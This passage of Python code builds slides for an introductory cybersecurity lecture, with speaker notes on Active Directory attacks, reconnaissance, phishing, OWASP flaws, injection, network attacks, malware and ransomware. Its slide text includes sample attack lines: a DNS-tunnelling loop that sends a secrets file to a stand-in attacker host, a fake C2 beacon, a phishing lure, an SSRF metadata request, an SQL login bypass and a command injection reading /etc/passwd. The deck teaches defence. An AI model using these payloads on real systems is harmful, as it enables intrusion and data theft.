    add_card(s11, 0.8, 1.6, 5.7, 4.8, "[ ACTIVE DIRECTORY ATTACK ARSENAL ]", [
        "> Pass-the-Hash (PtH):",
        "  Authenticating to remote machines using captured NTLM hashes",
        "  without ever cracking the plaintext password.",
        "> Kerberoasting:",
        "  Requesting Kerberos TGS service tickets for SPNs and cracking",
        "  the RC4/AES hashes offline with hashcat.",
        "> BloodHound Graph Analysis:",
        "  Mapping the shortest path of ACL misconfigurations to Domain Admin.",
        "> Golden Ticket Attack:",
        "  Stealing the KRBTGT hash to forge tickets valid for 10 years."
    ], BORDER_RED, False)

    add_card(s11, 6.8, 1.6, 5.7, 4.8, "[ EXFILTRATION & C2 TELEMETRY ]", [
        "# BloodHound query finding path to Domain Admin:",
        "MATCH p=(u:User)-[r:AdminTo*1..]->(c:Computer) RETURN p",
        "",
        "# Covert DNS Tunneling for Data Exfiltration:",
        "$ while read line; do dig $line.c2.attacker.com; done < secrets.txt",
        "",
        "# Telemetry: Encrypted HTTPS / WebSocket Beaconing",
        "POST /analytics/v1/collect HTTP/1.1",
        "Host: c2-telemetry.org",
        "Cookie: session=BASE64_ENCRYPTED_EXFIL_DATA..."
    ], BORDER_LIME, True)

    add_footer_banner(s11, "DEFENSE STRATEGY: Network micro-segmentation, Kerberos hardening, LAPS (Local Admin Password Solution), and Tiered Admin models.", BORDER_RED)

    set_notes(s11,
        say="Over 90% of Fortune 500 companies and enterprise environments use Microsoft Active Directory. Once inside, attackers use BloodHound to graph out every trust relationship, user permission, and group membership. They execute Kerberoasting to harvest service accounts, or Pass-the-Hash to hop from desktop to desktop via SMB on port 445 until they reach the Domain Controller. Data exfiltration often happens over DNS tunneling or covert HTTPS beacons disguised as routine analytics traffic.",
        simple="Lateral movement is hopping from computer to computer across the office network until finding the crown jewels.",
        analogy="Like a submarine compartment: If the watertight doors between rooms aren't sealed (no network segmentation), a leak in one room floods the entire vessel.",
        question="If the passwords are encrypted, how can an attacker use Pass-the-Hash to log into another computer without knowing the password?",
        transition="Let's put this into practice right now. Let's do our first interactive live demo: Let's Think Like a Hacker!"
    )

    # -------------------------------------------------------------
    # SLIDE 12: INTERACTIVE DEMO: LET'S THINK LIKE A HACKER
    # -------------------------------------------------------------
    s12 = prs.slides.add_slide(blank_layout)
    add_bg(s12)
    add_header(s12, "Interactive Act II :: Live Simulation", "Interactive Demo: 'Let's Think Like a Hacker'", TEXT_LIME)

    add_card(s12, 0.8, 1.6, 5.7, 4.8, "[ FICTIONAL TARGET: student-portal.example ]", [
        "Welcome to the College Portal Target Simulation:",
        "URL: https://student-portal.example/login.php",
        "",
        "AUDIENCE VOTE: What is your FIRST step as an ethical hacker?",
        "",
        "[ OPTION A ] Launch a massive automated password brute-force.",
        "[ OPTION B ] Perform deep reconnaissance & attack surface mapping.",
        "[ OPTION C ] Immediately attempt to drop the production database."
    ], BORDER_LIME, False)

    add_card(s12, 6.8, 1.6, 5.7, 4.8, "[ WHY OPTION B IS THE ONLY CORRECT ANSWER ]", [
        "[-] Option A (Brute Force):",
        "    Triggers account lockout policies, IP bans & WAF alarms.",
        "[-] Option C (Drop DB):",
        "    Illegal, destructive, unprofessional, and fails without auth.",
        "",
        "[+] Option B (Reconnaissance):",
        "    1. Inspect HTML source code & hidden JavaScript comments.",
        "    2. Find API endpoints in JS bundles (/api/v1/auth/internal).",
        "    3. Enumerate subdomains (staging-portal.example).",
        "    4. Discover robots.txt and sitemap.xml disclosures."
    ], BORDER_CYAN, True)

    add_footer_banner(s12, "INTERACTION POINT 02: Ask the auditorium to shout out or vote A, B, or C. Deconstruct the amateur vs. professional engineer mindset.", BORDER_LIME)

    set_notes(s12,
        say="Audience participation time! We have a fictional target: student-portal.example. You are tasked with assessing its security. What is your first move? Option A: Start brute-forcing passwords? Option B: Deep reconnaissance and attack surface mapping? Option C: Try to delete the database? Vote now! ... Almost all of you chose B, and here is why: Beginners rush to attack tools. Engineers and elite hackers map the architecture, inspect JavaScript bundles, find forgotten subdomains, and identify misconfigurations before ever sending a payload.",
        simple="Reconnaissance reveals the flaws; brute force just makes noise and gets your IP address blocked.",
        analogy="A professional surgeon takes X-rays and MRI scans before making an incision; they don't start randomly cutting.",
        question="What kind of sensitive clues do developers accidentally leave inside public client-side JavaScript files?",
        transition="Let's look at the attack surface intelligence that reconnaissance exposes."
    )

    # -------------------------------------------------------------
    # SLIDE 13: ATTACK SURFACE INTELLIGENCE
    # -------------------------------------------------------------
    s13 = prs.slides.add_slide(blank_layout)
    add_bg(s13)
    add_header(s13, "Perimeter Discovery :: Recon Intelligence", "Attack Surface Mapping: Subdomains, Cloud & Exposed APIs", TEXT_CYAN)

    add_card(s13, 0.8, 1.6, 5.7, 4.8, "[ COMMON RECON DISCOVERIES ]", [
        "> 1. Forgotten Staging Subdomains:",
        "     `dev-api.example.com` running with debug flags enabled",
        "> 2. Unprotected Cloud Buckets:",
        "     Public AWS S3 / Azure Blobs containing DB backups (.sql.gz)",
        "> 3. Exposed Git Repositories:",
        "     `https://portal.example/.git/` exposed to web crawler",
        "> 4. Shadow APIs & Legacy Endpoints:",
        "     `v1/reset-password` without rate-limiting or MFA check",
        "> 5. Admin Panels & Remote Management:",
        "     phpMyAdmin, Jenkins, Swagger UI open to the internet"
    ], BORDER_CYAN, False)

    add_card(s13, 6.8, 1.6, 5.7, 4.8, "[ RECONNAISSANCE TOOLING MATRIX ]", [
        "[+] Subdomain Enumeration: amass, subfinder, httpx",
        "[+] Directory & Endpoint Fuzzing: ffuf, gobuster, feroxbuster",
        "[+] Secret Scanning: truffleHog, gitleaks, GitGuardian",
        "[+] Cloud Bucket Scanners: cloudlist, s3scanner",
        "",
        "# Example ffuf fuzzing command:",
        "$ ffuf -u https://portal.example/FUZZ -w /wordlists/common.txt",
        "",
        "Discovered: 200 OK -> /swagger-ui.html (Full API Documentation!)",
        "Discovered: 301 Redirect -> /.git/ (Repository Downloadable!)"
    ], BORDER_LIME, True)

    add_footer_banner(s13, "ENGINEERING REMEDY: Continuous Attack Surface Management (ASM), automated CI/CD secret scanning, and zero public dev endpoints.", BORDER_CYAN)

    set_notes(s13,
        say="Look at what real reconnaissance reveals. A developer forgets to disable directory listing, or pushes an AWS access key to a public GitHub repo, or leaves a forgotten test server `dev-portal.college.edu` online with default credentials. Attackers don't have to break your primary firewall if you left a test server wide open on a forgotten subdomain. Your attack surface is everything connected to the internet that belongs to your organization.",
        simple="Attack surface is the total sum of all possible points where an unauthorized user can try to enter or extract data.",
        analogy="You can have the most advanced security guard at your front gate, but if your backyard fence has a broken plank, that's where intruders will enter.",
        question="How can automated CI/CD pipelines prevent secrets and API keys from ever being committed to production code?",
        transition="What happens when technical defenses are unbreakable? Attackers target the most vulnerable component: the human."
    )

    # -------------------------------------------------------------
    # SLIDE 14: SOCIAL ENGINEERING: THE HUMAN ATTACK SURFACE
    # -------------------------------------------------------------
    s14 = prs.slides.add_slide(blank_layout)
    add_bg(s14)
    add_header(s14, "Human Psychology :: Social Engineering", "The Human Attack Surface: Phishing to Deepfake Pretexting", TEXT_RED)

    add_card(s14, 0.8, 1.6, 5.7, 4.8, "[ SOCIAL ENGINEERING VECTORS ]", [
        "> 1. Phishing (Mass Email): Urgent panic lures",
        "> 2. Spear Phishing: Highly tailored to specific executive",
        "> 3. Smishing (SMS Phishing): Package delivery / bank alert links",
        "> 4. Vishing (Voice Phishing): Impersonating IT helpdesk",
        "> 5. Pretexting & Baiting: Dropping infected branded USB drives",
        "> 6. AI Deepfake Audio/Video:",
        "     Real-time voice cloning of CEOs authorizing wire transfers"
    ], BORDER_RED, False)

    add_card(s14, 6.8, 1.6, 5.7, 4.8, "[ ANATOMY OF A PHISHING LURE ]", [
        "From: IT-Support <admin@col1ege-portal-security.com>",
        "To: engineering-student@college.edu",
        "Subject: [URGENT] Account Termination in 30 Minutes!",
        "",
        "Dear Student,",
        "Your student ERP access has violated policy. Verify your",
        "credentials immediately to prevent permanent account deletion:",
        "",
        "-> [ CLICK HERE TO VERIFY IDENTITY ] <-",
        "",
        "[!] Psychological Triggers: Fear, Urgency, Authority, Disguise",
        "[!] Lookalike Domain: 'col1ege' (Letter 'l' replaced with '1')"
    ], BORDER_AMBER, True)

    add_footer_banner(s14, "INTERACTION POINT 03: Ask audience to spot 4 warning signs in the email lure. Human firewalls require continuous behavioral training.", BORDER_RED)

    set_notes(s14,
        say="Kevin Mitnick famously said: 'The human factor is truly that weakest link.' Look at this email lure on screen. An attacker exploits four psychological levers: Urgency, Fear, Authority, and Distraction. Look closely at the sender domain: col1ege with the number 1 instead of an 'l'. In 2024, attackers use AI voice cloning to impersonate CFOs over the phone. You can have a billion dollars in firewall infrastructure, but if an employee types their credentials into a cloned portal, the wall is bypassed.",
        simple="Social engineering is the art of manipulating people into voluntarily handing over confidential access or executing malicious code.",
        analogy="Instead of breaking through a bank's vault door, convincing the security guard to open it for you by dressing up as the vault maintenance technician.",
        question="Can you spot the subtle domain typosquatting in the sender address?",
        transition="Let's examine how attackers break passwords and bypass authentication systems."
    )

    # -------------------------------------------------------------
    # SLIDE 15: PASSWORD CRYPTANALYSIS & ENTROPY
    # -------------------------------------------------------------
    s15 = prs.slides.add_slide(blank_layout)
    add_bg(s15)
    add_header(s15, "Authentication Security :: Cryptanalysis", "Password Cryptanalysis: Entropy, Rainbow Tables & MFA", TEXT_CYAN)

    add_card(s15, 0.8, 1.6, 5.7, 4.8, "[ TIME TO BRUTE-FORCE CRACK (RTX 4090 GPU) ]", [
        "> 8 chars (lowercase only): < 1.2 seconds",
        "> 8 chars (mixed case + digits + symbols): ~ 7 minutes",
        "> 10 chars (mixed case + digits + symbols): ~ 3 weeks",
        "> 12 chars (mixed case + digits + symbols): ~ 200 years",
        "> 16 chars / 4-word Passphrase: ~ 3.5 BILLION years",
        "",
        "[!] Example: 'P@ssw0rd' -> Instant crack (< 0.001s via wordlist)",
        "[+] Example: 'correct-horse-battery-staple' -> Uncrackable entropy"
    ], BORDER_CYAN, False)

    add_card(s15, 6.8, 1.6, 5.7, 4.8, "[ ATTACK MECHANISMS & DEFENSE ]", [
        "# Password Hashing Evolution:",
        "[-] MD5 / SHA-1: BROKEN (Crackable in milliseconds via GPU)",
        "[-] Plain SHA-256: Vulnerable to GPU brute-force (billions/sec)",
        "[+] Bcrypt / Argon2id: Memory-hard & slow by design",
        "",
        "> Attack Vectors:",
        "  - Credential Stuffing (Reusing leaked DBs via automated bots)",
        "  - Rainbow Tables (Pre-computed hash lookups defeated by Salt)",
        "> Modern Defense:",
        "  - Passkeys & FIDO2 WebAuthn (Cryptographic hardware tokens)",
        "  - Password Managers generating 20+ character random strings"
    ], BORDER_LIME, True)

    add_footer_banner(s15, "ENGINEERING RULE: Passwords must be salted, hashed with memory-hard algorithms (Argon2id/Bcrypt), and backed by MFA.", BORDER_CYAN)

    set_notes(s15,
        say="Let's understand password entropy mathematically. An 8-character password using standard characters has limited combinations—a modern rig with an RTX 4090 can compute billions of NTLM or SHA-1 hashes per second. But if you switch to a 4-random-word passphrase like 'cyber-tunnel-quantum-laser', the search space explodes exponentially to billions of years. Furthermore, never store raw passwords—always use salted, memory-hard hashing like Argon2id or Bcrypt.",
        simple="Password length beats complexity; salt prevents rainbow tables; slow hashing algorithms defeat powerful graphics cards.",
        analogy="Trying to guess a 4-digit bicycle lock takes minutes. Trying to guess a 20-digit combination would take longer than the age of the universe.",
        question="Why does adding 'Salt' (random bytes) before hashing completely destroy pre-computed Rainbow Table attacks?",
        transition="Now let's move into the web application tier: The OWASP Top 10 vulnerabilities."
    )

    # -------------------------------------------------------------
    # SLIDE 16: WEB APPLICATION SECURITY & OWASP TOP 10
    # -------------------------------------------------------------
    s16 = prs.slides.add_slide(blank_layout)
    add_bg(s16)
    add_header(s16, "Application Layer :: Web Exploits", "Web Application Security: The OWASP Top 10 Landscape", TEXT_AMBER)

    add_card(s16, 0.8, 1.6, 5.7, 4.8, "[ THE TOP 5 VULNERABILITIES ]", [
        "> A01: Broken Access Control:",
        "  Accessing unauthorized objects by changing URL IDs (/user?id=102)",
        "> A02: Cryptographic Failures:",
        "  Exposing sensitive keys, using weak ciphers (DES/RC4), cleartext HTTP",
        "> A03: Injection (SQLi, Command, LDAP):",
        "  Untrusted user input executed as query or system commands",
        "> A04: Insecure Design:",
        "  Missing threat modeling, rate limiting, and business logic flaws",
        "> A05: Security Misconfiguration:",
        "  Default passwords, verbose stack traces, enabled debug endpoints"
    ], BORDER_AMBER, False)

    add_card(s16, 6.8, 1.6, 5.7, 4.8, "[ THE REMAINING TOP 10 & IMPACT ]", [
        "> A06: Vulnerable & Outdated Components (Log4j CVE-2021-44228)",
        "> A07: Identification & Authentication Failures (No brute-force limit)",
        "> A08: Software & Data Integrity Failures (Insecure Deserialization)",
        "> A09: Security Logging & Monitoring Failures (Unnoticed breaches)",
        "> A10: Server-Side Request Forgery (SSRF):",
        "  Forcing backend server to query internal AWS metadata API",
        "  Example: `GET /proxy?url=http://169.254.169.254/latest/meta-data/`"
    ], BORDER_RED, False)

    add_footer_banner(s16, "KEY LESSON: 90% of web breaches occur because developers trust user input without validation and boundary checks.", BORDER_AMBER)

    set_notes(s16,
        say="The Open Web Application Security Project (OWASP) Top 10 represents the most critical web vulnerabilities in the world. Number one is Broken Access Control—where changing a number in the URL lets you view someone else's grades or bank account. Number three is Injection—where input is misinterpreted as code. And Number ten is SSRF, Server-Side Request Forgery, which famously caused the Capital One breach by tricking the server into dumping cloud metadata.",
        simple="Web vulnerabilities happen when an application assumes data sent from the browser is honest, safe, and unaltered.",
        analogy="Giving a waiter your dinner order, but you write 'Give me the cash register' on the napkin, and the kitchen actually hands you the money.",
        question="Why is Broken Access Control more common than classic SQL Injection in modern web applications?",
        transition="Let's deconstruct SQL Injection step-by-step to see how code and data get dangerously mixed."
    )

    # -------------------------------------------------------------
    # SLIDE 17: DEEP-DIVE: SQL & COMMAND INJECTION
    # -------------------------------------------------------------
    s17 = prs.slides.add_slide(blank_layout)
    add_bg(s17)
    add_header(s17, "Vulnerability Mechanics :: Injection Flaws", "Deep Dive: SQL Injection & OS Command Injection", TEXT_RED)

    add_card(s17, 0.8, 1.6, 5.7, 4.8, "[ VULNERABLE SQL INJECTION ANATOMY ]", [
        "# Flawed Backend PHP Code (String Concatenation):",
        "$query = \"SELECT * FROM users WHERE user='\" . $username .",
        "         \"' AND pass='\" . $password . \"';\";",
        "",
        "# Attacker Inputs into Username field:",
        "admin' OR '1'='1' -- ",
        "",
        "# Resulting Query Executed by SQL Engine:",
        "SELECT * FROM users WHERE user='admin' OR '1'='1' -- ' AND ...",
        "",
        "[!] Logic Evaluates to TRUE for all rows! Admin session granted."
    ], BORDER_RED, True)

    add_card(s17, 6.8, 1.6, 5.7, 4.8, "[ OS COMMAND INJECTION ANATOMY ]", [
        "# Vulnerable Python Ping Diagnostic Tool:",
        "ip = request.args.get('ip')",
        "os.system('ping -c 1 ' + ip)",
        "",
        "# Attacker Input into 'ip' parameter:",
        "8.8.8.8 ; cat /etc/passwd",
        "",
        "# Resulting System Execution:",
        "ping -c 1 8.8.8.8 ; cat /etc/passwd",
        "",
        "[!] Terminal Shell Spawns -> Server Dumped -> RCE Achieved!"
    ], BORDER_LIME, True)

    add_footer_banner(s17, "GOLDEN ENGINEERING AXIOM: NEVER concatenate untrusted user input into an interpreter, SQL engine, or system shell.", BORDER_RED)

    set_notes(s17,
        say="Look closely at these code snippets. In SQL Injection, the developer used string concatenation. The attacker inputs `admin' OR '1'='1' --`. The single quote closes the string early, `'1'='1'` evaluates to true, and the double-dash comments out the password check completely! The database logs you in as admin. In command injection, chaining a semicolon `; cat /etc/passwd` executes a shell command right on the host OS. This is Remote Code Execution.",
        simple="Injection happens when data sent by a user is mistakenly executed by the server as code.",
        analogy="You fill out a job application form, and where it says 'Name', you write 'Fire the CEO and make me boss', and HR blindly executes it.",
        question="How does a parameterized query structurally prevent this from ever happening?",
        transition="Let's look at the exact engineering defenses that neutralize injection permanently."
    )

    # -------------------------------------------------------------
    # SLIDE 18: SECURE WEB DEFENSE ENGINEERING
    # -------------------------------------------------------------
    s18 = prs.slides.add_slide(blank_layout)
    add_bg(s18)
    add_header(s18, "Defensive Engineering :: Secure Coding", "Web Defense Engineering: Parameterization & Least Privilege", TEXT_LIME)

    add_card(s18, 0.8, 1.6, 5.7, 4.8, "[ THE SECURE REMEDY: PARAMETERIZED QUERIES ]", [
        "# Secure Implementation (Prepared Statements in Python PDO/DBAPI):",
        "cursor.execute(",
        "    \"SELECT id, role FROM users WHERE user = %s AND pass_hash = %s\",",
        "    (username, hashed_password)",
        ")",
        "",
        "[+] How it works under the hood:",
        "  1. The SQL query structure is pre-compiled into bytecode by the DB.",
        "  2. User parameters are treated purely as literal string values.",
        "  3. Even if input contains ' OR 1=1 --, it is treated as a literal username string.",
        "  4. Injection is mathematically impossible!"
    ], BORDER_LIME, True)

    add_card(s18, 6.8, 1.6, 5.7, 4.8, "[ DEFENSE-IN-DEPTH ARCHITECTURE ]", [
        "> 1. Strict Input Validation & Allowlisting:",
        "     Reject unexpected characters at API boundary (regex, Pydantic)",
        "> 2. Web Application Firewall (WAF):",
        "     Cloudflare, AWS WAF inspecting HTTP payloads for signature anomalies",
        "> 3. Database Least Privilege:",
        "     Web app user has only SELECT/INSERT, never DROP or ALTER permissions",
        "> 4. Security Headers & CSP:",
        "     Content-Security-Policy blocking unauthorized script injection (XSS)"
    ], BORDER_CYAN, False)

    add_footer_banner(s18, "SECURITY PRINCIPLE: Defense-in-Depth. Never rely on a single defensive layer; assume one layer will be bypassed.", BORDER_LIME)

    set_notes(s18,
        say="Here is how engineers fix injection forever: Prepared statements and parameterized queries. When you parameterize, the database engine compiles the SQL command structure first, and treats user input strictly as literal string values. The query cannot be altered at runtime. Combine this with strict input validation, Web Application Firewalls, and database least privilege, and you achieve Defense-in-Depth.",
        simple="Parameterized queries separate the instructions from the data so user input can never become code.",
        analogy="Putting luggage through an airport baggage scanner inside a sealed transparent bin: The luggage is inspected as inert cargo, not allowed into the cockpit.",
        question="If parameterized queries completely prevent SQL injection, why do we still see SQL injection breaches today?",
        transition="Let's zoom out from the application layer to the network: What happens when you type https://google.com?"
    )

    # -------------------------------------------------------------
    # SLIDE 19: NETWORK PACKET JOURNEY
    # -------------------------------------------------------------
    s19 = prs.slides.add_slide(blank_layout)
    add_bg(s19)
    add_header(s19, "Network Engineering :: Protocol Stack", "The Packet Journey: What Happens When You Request https://google.com?", TEXT_CYAN)

    add_card(s19, 0.8, 1.6, 5.7, 4.8, "[ THE 7-STEP PROTOCOL TRAVERSAL ]", [
        "1. Browser Cache & OS Resolver check local DNS table",
        "2. DNS Query over UDP port 53 (Root -> TLD .com -> Google Auth NS)",
        "3. ARP Resolution: Maps Gateway IP to MAC address on LAN",
        "4. TCP 3-Way Handshake (SYN -> SYN-ACK -> ACK) on port 443",
        "5. TLS 1.3 Handshake: ECDH Key Exchange, Certificate Validation",
        "6. HTTP/2 or HTTP/3 Encrypted GET Request transmitted",
        "7. Web Server responds with encrypted HTML/CSS payload"
    ], BORDER_CYAN, False)

    add_card(s19, 6.8, 1.6, 5.7, 4.8, "[ INTERACTIVE AUDIENCE MYSTERY ]", [
        "# Where can an attacker intercept or attack this journey?",
        "",
        "[!] At Step 2: DNS Spoofing / Cache Poisoning -> Fake IP returned",
        "[!] At Step 3: ARP Spoofing -> Man-in-the-Middle on local Wi-Fi",
        "[!] At Step 4: TCP SYN Flood -> Crashing web server availability",
        "[!] At Step 5: Rogue CA Certificate -> Decrypting TLS traffic",
        "[!] At Step 6: BGP Hijacking -> Rerouting global internet traffic routes"
    ], BORDER_RED, True)

    add_footer_banner(s19, "INTERACTION POINT 04: Ask students to identify which OSI layer each attack occurs on (Layer 2, 3, 4, or 7).", BORDER_CYAN)

    set_notes(s19,
        say="Let's trace the journey of a single packet when you open https://google.com. You type the URL. Your OS issues a DNS query over UDP 53. ARP resolves the local gateway's MAC address on Layer 2. A TCP 3-way handshake opens a reliable stream. A TLS 1.3 cryptographic handshake establishes an ephemeral AES session key. Finally, the encrypted HTTP GET request is sent. Every single one of these steps was designed in the 1980s without security, and has a corresponding attack vector!",
        simple="A web request is a relay race across physical cables, routing tables, and cryptographic handshakes.",
        analogy="Sending a certified letter: Looking up the address in the phonebook (DNS), hiring a courier (TCP), sealing the letter in a tamper-proof encrypted envelope (TLS), and handing it to the recipient.",
        question="If TLS encrypts your HTTP data, why can an attacker on public Wi-Fi still see which domain you are connecting to?",
        transition="Let's examine how attackers weaponize these network protocols."
    )

    # -------------------------------------------------------------
    # SLIDE 20: NETWORK ATTACK VECTORS: MITM TO DDOS
    # -------------------------------------------------------------
    s20 = prs.slides.add_slide(blank_layout)
    add_bg(s20)
    add_header(s20, "Network Exploits :: Interception & Flooding", "Network Attack Vectors: ARP Spoofing, MitM & Weaponized DDoS", TEXT_RED)

    add_card(s20, 0.8, 1.6, 5.7, 4.8, "[ MAN-IN-THE-MIDDLE (MITM) MECHANICS ]", [
        "> ARP Spoofing (Layer 2 Poisoning):",
        "  Attacker broadcasts gratuitous ARP replies telling the LAN:",
        "  'I am the Gateway Router' & telling Router 'I am Victim'.",
        "  All traffic routes through the attacker's network interface (Wireshark).",
        "",
        "> DNS Hijacking & Poisoning:",
        "  Forging UDP DNS response packets before the legitimate resolver responds.",
        "  Victim is redirected to a cloned phishing server."
    ], BORDER_RED, False)

    add_card(s20, 6.8, 1.6, 5.7, 4.8, "[ WEAPONIZED DISTRIBUTED DOS (DDOS) ]", [
        "> Volumetric NTP/DNS Amplification:",
        "  Attacker sends spoofed request to vulnerable UDP reflection servers.",
        "  A 50-byte query generates a 4,000-byte response reflected at the victim.",
        "  Amplification factor: 50x - 100x traffic multiplier!",
        "",
        "# Defenses:",
        "[+] Dynamic ARP Inspection (DAI) & DHCP Snooping on switches",
        "[+] DNSSEC (Cryptographic DNS verification)",
        "[+] Anycast Cloud Scrubbing Centers (Cloudflare, Akamai)"
    ], BORDER_AMBER, True)

    add_footer_banner(s20, "ENGINEERING PRINCIPLE: Legacy protocols assumed implicit trust. Modern security enforces Zero Trust and mutual cryptographic verification.", BORDER_RED)

    set_notes(s20,
        say="Look at ARP spoofing. Ethernet switches rely on ARP tables to map IP addresses to MAC addresses. ARP has zero authentication. Any laptop on the Wi-Fi can send an ARP reply saying: 'I am the default gateway router.' Suddenly, all traffic flows through that laptop. On the volumetric side, DDoS attacks use UDP amplification—sending small requests with spoofed victim IP addresses to open DNS or NTP servers, causing terabits of reflected traffic to overwhelm the victim's pipes.",
        simple="ARP spoofing is an attacker tricking your laptop into thinking they are the router; DDoS is drowning a server in fake traffic so nobody else can get through.",
        analogy="DDoS is like ordering 10,000 pizzas to someone's house simultaneously so their driveway is completely blocked and real visitors cannot enter.",
        question="Why are UDP-based protocols susceptible to reflection attacks while TCP protocols are not?",
        transition="Let's look at the software payload side: The malware ecosystem."
    )

    # -------------------------------------------------------------
    # SLIDE 21: THE MALWARE ECOSYSTEM & TAXONOMY
    # -------------------------------------------------------------
    s21 = prs.slides.add_slide(blank_layout)
    add_bg(s21)
    add_header(s21, "Malicious Software :: Taxonomy & Architecture", "The Malware Ecosystem: From Worms to Kernel Rootkits", TEXT_AMBER)

    add_card(s21, 0.8, 1.6, 5.7, 4.8, "[ MALWARE CLASSIFICATION MATRIX ]", [
        "> 1. Virus: Infects legitimate host files; requires user execution.",
        "> 2. Worm: Self-replicating autonomous network spreader (e.g. Conficker).",
        "> 3. Trojan: Disguised as legitimate software (e.g. cracked game/tool).",
        "> 4. Spyware / Infostealer: Steals keystrokes, clipboard, session tokens.",
        "> 5. Botnet Agent: Turns host into remotely commanded zombie node (Mirai).",
        "> 6. Rootkit (Ring 0 / Ring -1): Hooks kernel/hypervisor to hide processes."
    ], BORDER_AMBER, False)

    add_card(s21, 6.8, 1.6, 5.7, 4.8, "[ KERNEL HOOKING & C2 ARCHITECTURE ]", [
        "# Ring 0 Kernel Driver Rootkit Execution:",
        "[+] Direct Kernel Object Manipulation (DKOM):",
        "    Removes malware PID from ActiveProcessLinks linked list.",
        "    Malware runs at 100% CPU, but Windows Task Manager shows 0%!",
        "",
        "# Command & Control (C2) Communication Channels:",
        "  - Domain Generation Algorithms (DGA): Generates 1,000 domains/day",
        "  - Steganography: Hiding encrypted C2 commands inside JPEG memes",
        "  - Telegram / Discord Bots as covert C2 command channels"
    ], BORDER_LIME, True)

    add_footer_banner(s21, "SECURITY DOCTRINE: Signature-based AV is dead. Modern defense requires Behavioral EDR, Kernel Patch Protection, and Secure Boot.", BORDER_AMBER)

    set_notes(s21,
        say="Malware is not one single thing. It ranges from trojans disguised as cracked engineering software to self-propagating worms and Ring-0 Kernel Rootkits. A rootkit modifies the operating system's kernel data structures directly—using Direct Kernel Object Manipulation to unhook its process ID from the kernel process list. The malware is running, stealing keys, but Windows Task Manager and standard antivirus cannot see it because the OS itself is lying to them.",
        simple="A rootkit doesn't hide inside a folder; it infects the operating system's brain so the OS doesn't even know the malware exists.",
        analogy="A spy who replaces the security cameras in a building with a looping video feed so the guards see an empty hallway while the vault is emptied.",
        question="If a rootkit runs in Kernel Ring 0, can regular user-space Antivirus detect it?",
        transition="Let's look at the most lucrative malware in modern history: Ransomware."
    )

    # -------------------------------------------------------------
    # SLIDE 22: RANSOMWARE ARCHITECTURE & DOUBLE EXTORTION
    # -------------------------------------------------------------
    s22 = prs.slides.add_slide(blank_layout)
    add_bg(s22)
    add_header(s22, "Extortion Operations :: Ransomware Economics", "Ransomware Architecture: Double Extortion & Crypto Sabotage", TEXT_RED)

    add_card(s22, 0.8, 1.6, 5.7, 4.8, "[ RANSOMWARE EXECUTION PIPELINE ]", [
        "1. Infiltration & Credential Harvesting (Weeks before detonation)",
        "2. Locate & Destroy Backups (Delete VSS Volume Shadow Copies)",
        "3. High-Speed Multi-Threaded File Encryption:",
        "   - Generates local random AES-256 / ChaCha20 symmetric keys",
        "   - Encrypts target files (.docx, .pdf, .sql, .vhdx)",
        "   - Encrypts the symmetric keys with attacker's Master RSA-4096 Public Key",
        "4. Drop Ransom Note & Change Desktop Wallpaper"
    ], BORDER_RED, False)

    add_card(s22, 6.8, 1.6, 5.7, 4.8, "[ THE DOUBLE & TRIPLE EXTORTION MODEL ]", [
        "> Extortion 1: 'Pay \$5,000,000 for the decryption key.'",
        "> Extortion 2: 'Pay another \$2,000,000 or we publish your confidential customer data and source code on our leak site.'",
        "> Extortion 3: Contacting affected customers directly to pressure victim.",
        "",
        "# Engineering Defense Architecture:",
        "[+] Immutable Offline Backups (Write-Once-Read-Many WORM storage)",
        "[+] Least Privilege service accounts preventing mass file modification",
        "[+] Honey-files & Canary tokens triggering automated isolation"
    ], BORDER_LIME, True)

    add_footer_banner(s22, "CRITICAL REALIZATION: Having backups is no longer enough because attackers exfiltrate and threaten to leak your data before encrypting it.", BORDER_RED)

    set_notes(s22,
        say="Ransomware has evolved from a lone hacker locking a laptop to multi-billion-dollar transnational syndicates running Ransomware-as-a-Service. Look at the math: They use hybrid cryptography—AES-256 for blazing fast encryption of gigabytes of files, then seal the AES key with an RSA-4096 public key. Without the attacker's private key, reversing the math is physically impossible. Even worse, they practice Double Extortion: Stealing your data first, so even if you restore from backups, they threaten to publish your trade secrets.",
        simple="Ransomware locks your data with uncrackable math and threatens to publish it unless an extortion fee is paid in cryptocurrency.",
        analogy="A criminal who kidnaps your business records, locks them in a titanium safe, and threatens to post copies on the internet if you don't pay.",
        question="Why is paying the ransom considered dangerous and strongly discouraged by law enforcement?",
        transition="Let's now step into the highest tier of cybersecurity: Cyber Warfare and Geopolitics."
    )

    # -------------------------------------------------------------
    # SLIDE 23: THE FIFTH DOMAIN OF WARFARE
    # -------------------------------------------------------------
    s23 = prs.slides.add_slide(blank_layout)
    add_bg(s23)
    add_header(s23, "Geopolitics & Military Cyber :: The 5th Domain", "The Fifth Domain of Warfare: Geopolitics & Kinetic Cyber Weapons", TEXT_RED)

    add_card(s23, 0.8, 1.6, 5.7, 4.8, "[ THE 5 DOMAINS OF WARFARE ]", [
        "1. Land",
        "2. Sea",
        "3. Air",
        "4. Space",
        "5. CYBERSPACE (The only human-engineered domain)",
        "",
        "> Characteristics of Cyber Warfare:",
        "  - Attribution Problem: Plausible deniability via proxies",
        "  - Asymmetric Power: Small groups can paralyze superpowers",
        "  - Zero Border Constraints: Attacks travel at speed of light",
        "  - Dual-Use Weapons: Exploits target military and civilian targets"
    ], BORDER_RED, False)

    add_card(s23, 6.8, 1.6, 5.7, 4.8, "[ STATE-SPONSORED THREAT TARGETS ]", [
        "[!] Power Grids & Nuclear Centrifuges (Blackouts & Physical Damage)",
        "[!] Satellite Communications (Viasat KA-SAT disruption)",
        "[!] Water Treatment Plants (Manipulating chemical dosing levels)",
        "[!] Healthcare Systems & Hospital Networks",
        "[!] Global Supply Chains & Semiconductor Intellectual Property",
        "",
        "# Doctrine: Cyber weapons are designed to achieve kinetic effects",
        "# without deploying a single soldier or firing a single missile."
    ], BORDER_AMBER, True)

    add_footer_banner(s23, "WARFARE SHIFT: Cyberspace allows an adversary to attack a nation's critical power grid and water supply from 10,000 miles away.", BORDER_RED)

    set_notes(s23,
        say="Welcome to the Fifth Domain of Warfare. For centuries, military conflict took place on land, sea, air, and space. Cyberspace is the fifth domain—and it is the only domain entirely created by engineers. In cyber warfare, lines between civilian and military infrastructure are blurred. An adversary doesn't need to drop a bomb to disable a power grid; they can inject malicious ladder logic into an industrial PLC controller to cause a turbine to physically self-destruct.",
        simple="Cyber warfare is the use of digital attacks by nation-states to cause physical damage, financial destruction, and military disruption.",
        analogy="Turning off a city's electricity grid by hacking the computer control room instead of bombing the power substation.",
        question="Why is it so difficult for governments to legally prove who launched a nation-state cyber attack?",
